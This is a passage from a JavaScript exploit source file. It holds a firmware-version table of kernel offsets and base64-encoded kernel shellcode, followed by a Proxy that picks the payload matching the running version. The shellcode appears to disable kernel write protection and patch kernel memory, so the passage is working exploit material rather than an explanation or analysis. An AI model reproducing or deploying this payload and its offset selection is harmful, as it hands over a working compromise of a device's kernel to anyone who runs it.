        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wQAAL7rBAAAv5Dp//9BuOsAAABmiYEDdxsAuOsEAABBuesAAABBuusAAABmiYGsxC8AQbvrAAAAuJDp//9IgcJxeQQAZomxE3cbAGaJuTN3GwBmRImBxH9iAMaBzQoAAOvGgU3UKwDrxoGR1CsA68aBDdUrAOvGgVHVKwDrxoH91isA68aBrdsrAOvGgX3cKwDrZkSJia+IYgDHgZAEAAAAAAAAxoHCBAAA62ZEiZG5BAAAZkSJmbUEAADGgRYZOQDrZomBxHEbAMeBeHcbAJDpPAHHgRDdOwBIMcDDxoGapx8AN8aBnacfADfHgYAtEAECAAAASImRiC0QAceBrC0QAQEAAAAPIMBIDQAAAQAPIsAxwMM=',

      lk__error: 0x1a0f0,
    },
    0x52: {
      k_kl_lock: 0xe6c60,
      k_shellcode:
        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wQAAL7rBAAAv5Dp//9BuOsAAABmiYGjdxsAuOsEAABBuesAAABBuusAAABmiYGsyC8AQbvrAAAAuJDp//9IgcIQ1QQAZomxs3cbAGaJudN3GwBmRImBxINiAMaBzQoAAOvGge3UKwDrxoEx1SsA68aBrdUrAOvGgfHVKwDrxoGd1ysA68aBTdwrAOvGgR3dKwDrZkSJia+MYgDHgZAEAAAAAAAAxoHCBAAA62ZEiZG5BAAAZkSJmbUEAADGgRYdOQDrZomBZHIbAMeBGHgbAJDpPAHHgRDhOwBIMcDDxoE6qB8AN8aBPagfADfHgYAtEAECAAAASImRiC0QAceBrC0QAQEAAAAPIMBIDQAAAQAPIsAxwMM=',
    },
  },
  14: {
    0: {
      k_jmp_qword_ptr_rsi: 0x250be,
      k_shellcode:
        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wQAAL7rBAAAv5Dp//9BuOsAAABmiYFDehsAuOsEAABBuesAAABBuusAAABmiYFcyy8AQbvrAAAAuJDp//9IgcL+TgIAZomxU3obAGaJuXN6GwBmRImBhIZiAMaBzQoAAOvGgZ3XKwDrxoHh1ysA68aBXdgrAOvGgaHYKwDrxoFN2isA68aB/d4rAOvGgc3fKwDrZkSJiW+PYgDHgZAEAAAAAAAAxoHCBAAA62ZEiZG5BAAAZkSJmbUEAADGgcYfOQDrZomBBHUbAMeBuHobAJDpPAHHgcDjOwBIMcDDxoHaqh8AN8aB3aofADfHgYAtEAECAAAASImRiC0QAceBrC0QAQEAAAAPIMBIDQAAAQAPIsAxwMM=',

      lk__error: 0x25e70,
    },
    2: {
      k_kl_lock: 0xe6c30,
      k_jmp_qword_ptr_rsi: 0xcf3f44,
      k_shellcode:
        'uYIAAMAPMkjB4iCJwEgJwkiNikD+//8PIMBIJf///v8PIsC46wQAAL7rBAAAv5Dp//9BuOsAAABmiYFjfBsAuOsEAABBuesAAABBuusAAABmiYG8zi8AQbvrAAAAuJDp//9IgcIboXwAZomxc3wbAGaJuZN8GwBmRImBBItiAMaBzQoAAOvGgZ3aKwDrxoHh2isA68aBXdsrAOvGgaHbKwDrxoFN3SsA68aB/eErAOvGgc3iKwDrZkSJie+TYgDHgZAEAAAAAAAAxoHCBAAA62ZEiZG5BAAAZkSJmbUEAADGgTYjOQDrZomBJHcbAMeB2HwbAJDpPAHHgZDnOwBIMcDDxoHarh8AN8aB3a4fADfHgYAtEAECAAAASImRiC0QAceBrC0QAQEAAAAPIMBIDQAAAQAPIsAxwMM=',
    },
  },
};

const impl_cache = new Map();
const impl = new Proxy(impl_map, {
  get(target, prop) {
    if (impl_cache.has(prop)) {
      return impl_cache.get(prop);
    }

    for (let major = version.major; major >= 0; major--) {
      if (major in target) {
        const minor_max = major === version.major ? version.minor : 0xff;

        for (let minor = minor_max; minor >= 0; minor--) {
          if (minor in target[major] && prop in target[major][minor]) {
            const value = target[major][minor][prop];
            if (value === null) {
              throw new Error(`${prop} is not supported for ${version}`);
            }

            if (value !== undefined) {
              impl_cache.set(prop, value);
              return value;
            }
          }
        }
      }
    }

    throw new Error(`${version} has no ${prop} !!`);
  },
});
